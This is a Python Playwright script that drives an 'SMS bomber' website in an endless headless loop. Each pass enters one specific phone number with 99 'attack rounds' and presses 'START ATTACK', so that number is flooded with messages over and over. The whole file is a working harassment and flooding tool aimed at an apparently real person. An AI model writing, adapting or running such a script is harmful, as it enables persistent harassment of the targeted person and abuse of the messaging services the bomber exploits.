import time
from playwright.sync_api import sync_playwright

URL = "https://sabuj-bomb.vercel.app"
PHONE_NUMBER = "01834506151"
ATTACK_ROUNDS = "99"

BROWSER_ARGS = [
    "--no-sandbox",
    "--disable-dev-shm-usage",
    "--disable-gpu",
    "--no-zygote",
]


def apply_lightweight_routing(context):
    def handle_route(route):
        req_type = route.request.resource_type
        if req_type in ("image", "media"):
            route.abort()
        else:
            route.continue_()

    context.route("**/*", handle_route)


def get_input_locator(page):
    loc = page.locator("input:visible, textarea:visible, [role='textbox']:visible")
    if loc.count() == 0:
        loc = page.locator("input, textarea, [role='textbox']")
    return loc


def run_step(page):
    print(f"Opening URL: {URL}", flush=True)
    page.goto(URL, wait_until="domcontentloaded", timeout=30000)
    print("Current URL:", page.url, flush=True)

    first_btn = page.get_by_text("আক্রমণ শুরু করো", exact=False)
    if first_btn.count() > 0:
        first_btn.first.click(timeout=10000)
    else:
        page.locator("button:visible").first.click(timeout=10000)
    print("Clicked 'আক্রমণ শুরু করো'.", flush=True)

    inputs = get_input_locator(page)
    inputs.first.wait_for(state="visible", timeout=8000)

    inputs.nth(0).click(timeout=5000)
    inputs.nth(0).fill(PHONE_NUMBER, timeout=5000)
    print(f"Filled phone number: {PHONE_NUMBER}", flush=True)

    if inputs.count() > 1:
        inputs.nth(1).click(timeout=5000)
        inputs.nth(1).fill(ATTACK_ROUNDS, timeout=5000)
        print(f"Filled attack rounds: {ATTACK_ROUNDS}", flush=True)

    start_btn = page.get_by_text("START ATTACK", exact=False)
    if start_btn.count() > 0:
        start_btn.first.click(timeout=10000)
    else:
        page.locator("button:visible").last.click(timeout=10000)
    print("Clicked START ATTACK button.", flush=True)


def create_session(p):
    browser = p.chromium.launch(headless=True, args=BROWSER_ARGS)
    context = browser.new_context(viewport={"width": 1280, "height": 720})
    apply_lightweight_routing(context)
    page = context.new_page()
    page.set_default_timeout(15000)
    return browser, context, page


def close_session(browser, context):
    for obj in (context, browser):
        if obj is not None:
            try:
                obj.close()
            except Exception:
                pass


def main():
    print("BOT STARTED", flush=True)
    print("Single-session continuous loop initialized", flush=True)

    while True:
        browser = None
        context = None
        try:
            with sync_playwright() as p:
                browser, context, page = create_session(p)
                print("Playwright session ready.", flush=True)
                while True:
                    run_step(page)
        except Exception as e:
            print(f"ERROR: {e}", flush=True)
            close_session(browser, context)
            time.sleep(1)


if __name__ == "__main__":
    main()
